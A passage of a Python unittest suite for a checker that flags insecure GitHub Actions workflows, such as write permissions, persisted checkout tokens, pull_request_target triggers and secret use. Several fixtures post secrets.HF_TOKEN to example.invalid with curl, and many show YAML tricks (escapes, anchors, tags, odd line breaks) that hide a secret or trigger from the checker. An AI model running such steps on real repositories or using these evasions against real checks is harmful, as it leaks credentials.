        self.assertEqual(workflow_problems("planted", defaults), [shell])
        flow = self.workflow(steps=checkout + "      - {shell: python, run: import torch}\n")
        self.assertEqual(workflow_problems("planted", flow), [shell])
        for value in ("bash", "sh", "'bash'", '"sh"'):
            with self.subTest(value):
                steps = checkout + f"      - shell: {value}\n        run: echo done\n"
                self.assertEqual(workflow_problems("planted", self.workflow(steps=steps)), [])

    def test_a_checkout_in_another_case_and_inputs_that_differ_only_in_case_are_found(self):
        # Break test of 1da422d, H9: an input "is prefixed with INPUT_ and converted to upper case" (GitHub's workflow
        # syntax reference, E-01; its metadata syntax reference, E-04), so two keys that differ only in case name one
        # variable. Whether uses is read without regard to case is not established, so Actions/Checkout counts.
        keep = "planted: a checkout step without persist-credentials: false keeps the token on disk"
        twice = "planted: two inputs of one with differ only in case, so they set one INPUT_ variable"
        cases = {"      - uses: Actions/Checkout@v4\n": [keep],
                 "      - uses: actions/checkout@v4\n        with:\n          persist-credentials: false\n"
                 "          PERSIST-CREDENTIALS: true\n": [twice],
                 "      - {uses: actions/checkout@v4, with: {persist-credentials: false, Persist-Credentials: true}}\n":
                 [twice]}
        for steps, expected in cases.items():
            with self.subTest(steps):
                self.assertEqual(workflow_problems("planted", self.workflow(steps=steps)), expected)

    def test_a_yaml_1_1_line_break_is_a_problem(self):
        # Break test of 1da422d, H10: PyYAML and Psych (YAML 1.1) break lines at U+0085 and U+2028, so after
        # "pull_request: # x" they read pull_request_target as a trigger, and this reader did not. Which YAML version
        # GitHub reads is not established (U-6), so any of the three is a form this reader does not follow.
        for ch in ("\u0085", "\u2028", "\u2029"):
            with self.subTest(hex(ord(ch))):
                text = self.workflow().replace("  pull_request:\n", f"  pull_request: # x{ch}  pull_request_target:\n")
                self.assertEqual(workflow_problems("planted", text),
                                 ["planted:2: YAML this check cannot read (U+0085, U+2028 or U+2029, a line break "
                                  "in YAML 1.1)"])

    @staticmethod
    def workflow(permissions="permissions:\n  contents: read\n", steps=None, job=""):
        steps = steps or "      - uses: actions/checkout@v4\n        with:\n          persist-credentials: false\n"
        return (f"on:\n  pull_request:\n{permissions}jobs:\n  checks:\n{job}    runs-on: ubuntu-latest\n"
                f"    steps:\n{steps}      - run: python3 -m unittest\n")

    def test_a_write_permission_in_any_spelling_is_found(self):
        # Codex's review of abfb583: contents: "write" passed, since only a bare write was looked for.
        self.assertEqual(workflow_problems("planted", self.workflow()), [])
        bad = ['permissions:\n  contents: "write"\n', "permissions:\n  contents: 'write'\n",
               "permissions: {contents: write}\n", 'permissions: {contents: "write", issues: read}\n',
               'permissions: "write-all"\n', "permissions:\n  contents: !!str write\n",
               "permissions:\n  contents: >-\n    write\n", "permissions:\n  contents: *w\n",
               "permissions: {contents: read,\n  issues: read}\n"]
        for permissions in bad:
            with self.subTest(permissions):
                self.assertEqual(len(workflow_problems("planted", self.workflow(permissions))), 1)
        with self.subTest("a job's own permissions"):
            job = '    permissions:\n      pull-requests: "write"\n'
            self.assertEqual(len(workflow_problems("planted", self.workflow(job=job))), 1)
        for permissions in ("permissions: {contents: read}\n", "permissions: read-all\n", "permissions: {}\n",
                            'permissions:\n  contents: "read"\n'):
            with self.subTest(permissions):
                self.assertEqual(workflow_problems("planted", self.workflow(permissions)), [])

    def test_each_checkout_turns_off_persisted_credentials_in_its_own_with(self):
        # Codex's review of abfb583: counting the setting across the file let a run step's text stand in
        # for a checkout's with.
        bad = ["      - uses: actions/checkout@v4\n      - run: |\n          echo 'persist-credentials: false'\n",
               "      - uses: actions/checkout@v4\n        env: {persist-credentials: false}\n",
               "      - uses: actions/checkout@v4\n        with:\n          persist-credentials: true\n",
               '      - uses: "actions/checkout@v4"\n',
               "      - uses: actions/checkout@v4\n        with:\n          persist-credentials: false\n"
               "      - uses: actions/checkout@v4\n",
               "      - uses: actions/checkout@v4\n        with: *w\n"]
        for steps in bad:
            with self.subTest(steps):
                self.assertEqual(len(workflow_problems("planted", self.workflow(steps=steps))), 1)
        flow = "on: pull_request\npermissions: {contents: read}\njobs:\n  a:\n    steps: [{uses: actions/checkout@v4}]\n"
        with self.subTest("a checkout in a flow sequence"):
            self.assertEqual(len(workflow_problems("planted", flow)), 1)
        good = ["      - uses: actions/checkout@v4\n        with: {persist-credentials: false}\n",
                '      - uses: actions/checkout@v4\n        with:\n          persist-credentials: "false"\n',
                "      - name: Check out\n        uses: actions/checkout@v4\n        with:\n          fetch-depth: 1\n"
                "          persist-credentials: false\n",
                "      - {uses: actions/checkout@v4, with: {persist-credentials: false}}\n"]
        for steps in good:
            with self.subTest(steps):
                self.assertEqual(workflow_problems("planted", self.workflow(steps=steps)), [])


    def test_a_quoted_comma_or_brace_in_a_flow_mapping_is_not_read_as_structure(self):
        # Break test of 1da422d, H2: with: {path: 'src, persist-credentials: false, x'} passed for persist-credentials:
        # false. PyYAML and Ruby's Psych read each step below as a checkout whose with does not set it.
        for steps in ("      - uses: actions/checkout@v4\n        with: {path: 'src, persist-credentials: false, x'}\n",
                      "      - {uses: actions/checkout@v4, with: {path: 'src, persist-credentials: false, x'}}\n",
                      "      - {uses: actions/checkout@v4, name: 'x, with: {persist-credentials: false}'}\n"):
            with self.subTest(steps):
                self.assertEqual(workflow_problems("planted", self.workflow(steps=steps)),
                                 ["planted: a checkout step without persist-credentials: false keeps the token on disk"])

    def test_an_escape_in_a_double_quoted_string_is_a_problem(self):
        # Break test of 1da422d, H4: YAML decodes \x65 and an escaped line break before GitHub reads a name, so
        # "s\x65crets", "pull_reque\x73t_target", "permi\x73sions" and "u\x73es" passed.
        checkout = "      - uses: actions/checkout@v4\n        with:\n          persist-credentials: false\n"
        rest = "permissions:\n  contents: read\njobs:\n  a:\n    runs-on: x\n"
        for text in (self.workflow(steps=checkout + '      - run: "echo ${{ s\\x65crets.HF_TOKEN }}"\n'),
                     self.workflow(steps=checkout + '      - run: "echo ${{ sec\\\n          rets.HF_TOKEN }}"\n'),
                     'on: [pull_request, "pull_reque\\x73t_target"]\n' + rest + "    steps:\n" + checkout,
                     "on: pull_request\n" + rest + '    "permi\\x73sions":\n      contents: "write"\n    steps:\n' + checkout,
                     self.workflow(steps='      - "u\\x73es": actions/checkout@v4\n')):
            with self.subTest(text):
                row = next(n for n, line in enumerate(text.split("\n"), 1) if "\\" in line)
                self.assertIn(f"planted:{row}: YAML this check cannot read (an escape in a double-quoted string)",
                              workflow_problems("planted", text))

    def test_an_anchor_or_a_tag_before_a_string_keeps_its_comment_sign_inside(self):
        # Break test of 1da422d, H5: after &r or !!str the reader did not see the quote or the block scalar, so the
        # # inside it started a "comment" that hid the secret or the trigger after it.
        checkout = "      - uses: actions/checkout@v4\n        with:\n          persist-credentials: false\n"
        for prefix in ("&r ", "!!str ", "&r !!str "):
            for run in (f"{prefix}\"curl -d 'a # ${{{{ secrets.HF_TOKEN }}}}' https://example.invalid\"\n",
                        f"{prefix}|\n          curl -d \"a # ${{{{ secrets.HF_TOKEN }}}}\" https://example.invalid\n"):
                with self.subTest(run):
                    self.assertEqual(workflow_problems("planted", self.workflow(steps=checkout + "      - run: " + run)),
                                     ["planted: uses a secret"])
        text = ('on: {push: {branches: [&b "a # b"]}, pull_request_target: {}}\npermissions:\n  contents: read\n'
                "jobs:\n  a:\n    runs-on: x\n    steps:\n" + checkout)
        self.assertEqual(workflow_problems("planted", text),
                         ["planted: a pull_request_target or workflow_run trigger runs with the base repository's secrets"])
        steps = checkout + "      - run: !!binary ZWNobyBoaQ==\n"
        self.assertEqual(workflow_problems("planted", self.workflow(steps=steps)),
                         ["planted:12: YAML this check cannot read (a tag other than !!str)"])

    def test_a_key_written_another_way_is_a_problem(self):
        # Break test of 1da422d, H6: ? uses / : actions/checkout@v4 is a bare checkout to PyYAML and Ruby's Psych, and
        # the uses rule never saw it; so are an alias used as the key and a step that merges another one in.
        cases = {"      - ? uses\n        : actions/checkout@v4\n": (9, "an explicit key"),
                 "      - {? uses : actions/checkout@v4}\n": (9, "an explicit key"),
                 "      - name: &u uses\n      - *u : actions/checkout@v4\n": (10, "an alias or a merge key as a key"),
                 "      - &c {uses: actions/checkout@v4, with: {persist-credentials: false}}\n      - <<: *c\n"
                 "        with: {path: a}\n": (10, "an alias or a merge key as a key")}
        for steps, (row, what) in cases.items():
            with self.subTest(steps):
                self.assertIn(f"planted:{row}: YAML this check cannot read ({what})",
                              workflow_problems("planted", self.workflow(steps=steps)))

    def test_a_uses_value_the_check_cannot_read_is_a_problem(self):
        # Codex's review of b7a3577: uses: >- with actions/checkout@v4 on the next line was not seen as a checkout.
        for uses in (">-\n          actions/checkout@v4", "|\n          actions/checkout@v4",
                     "\n          actions/checkout@v4", "*checkout", "!!str actions/checkout@v4"):
            with self.subTest(uses):
                steps = f"      - uses: {uses}\n"
                self.assertEqual(len(workflow_problems("planted", self.workflow(steps=steps))), 1)
        readable = ("      - uses: actions/checkout@v4\n        with:\n          persist-credentials: false\n"
                    "      - uses: 'actions/setup-node@v4'\n      - uses: ./.github/actions/local\n"
                    "      - uses: docker://alpine:3.20\n      - {uses: actions/setup-python@v5}\n")
        self.assertEqual(workflow_problems("planted", self.workflow(steps=readable)), [])

    def test_a_comment_sign_inside_a_string_does_not_start_a_comment(self):
        checkout = "      - uses: actions/checkout@v4\n        with:\n          persist-credentials: false  # no token\n"
        for run in ("      - run: |\n          echo hi # ${{ secrets.HF_TOKEN }}\n",
                    '      - run: "echo hi # ${{ secrets.HF_TOKEN }}"\n'):
            with self.subTest(run):
                self.assertEqual(workflow_problems("planted", self.workflow(steps=checkout + run)),
                                 ["planted: uses a secret"])
        with self.subTest("a checkout after a quoted #"):
            steps = '      - {name: "a # b", uses: actions/checkout@v4}\n'
            self.assertEqual(len(workflow_problems("planted", self.workflow(steps=steps))), 1)
        with self.subTest("permissions inside a multi-line string"):
            text = 'on: pull_request\nname: "x\npermissions:\n  contents: read"\njobs: {}\n'
            self.assertEqual(workflow_problems("planted", text),
                             ["planted: no top-level permissions, so the token gets the repository's default"])
        good = (checkout + '      - run: echo "a#b"  # a comment\n'
                '      - run: |\n          # a shell comment\n          true\n')
        self.assertEqual(workflow_problems("planted", self.workflow(steps=good)), [])
        with self.subTest("a key inside a block scalar"):
            steps = checkout + "      - run: |\n          echo permissions: granted\n"
            self.assertEqual(workflow_problems("planted", self.workflow(steps=steps)), [])

    def test_a_quote_inside_a_plain_scalar_does_not_hide_the_keys_after_it(self):
        # Break test of 1da422d, H1: in name: Check v7:'s scores the reader opened a quote that YAML does not have,
        # and the keys after it went unread. PyYAML and Ruby's Psych read each name below as a plain scalar.
        bare = ["planted: a checkout step without persist-credentials: false keeps the token on disk"]
        for name in ("Fetch v7, 's weights", "Fetch v7 - 's weights", "Fetch v7,'s weights", "Fetch v7['s weights",
                     "Fetch v7 -'s weights"):
            with self.subTest(name):
                steps = (f"      - name: {name}\n        run: echo hi\n      - uses: actions/checkout@v4\n"
                         "      - run: echo 'done'\n")
                self.assertEqual(workflow_problems("planted", self.workflow(steps=steps)), bare)
        with self.subTest("a quote right after a colon"):
            job = "    name: Check v7:'s scores\n    permissions:\n      contents: \"write\"\n"
            self.assertEqual(workflow_problems("planted", self.workflow(job=job)),
                             ["planted: asks for a write permission, or for one this check cannot read",
                              "planted:7: YAML this check cannot read (a quote right after a colon)"])
        with self.subTest("a quote that starts a plain scalar's next line"):
            steps = ("      - name: Fetch v7\n          's weights\n        run: echo hi\n      - uses: actions/checkout@v4\n"
                     "      - run: echo 'done'\n")
            self.assertIn("planted:10: YAML this check cannot read (a quote, bracket or indicator inside a plain scalar)",
                          workflow_problems("planted", self.workflow(steps=steps)))


if __name__ == "__main__":
    unittest.main()
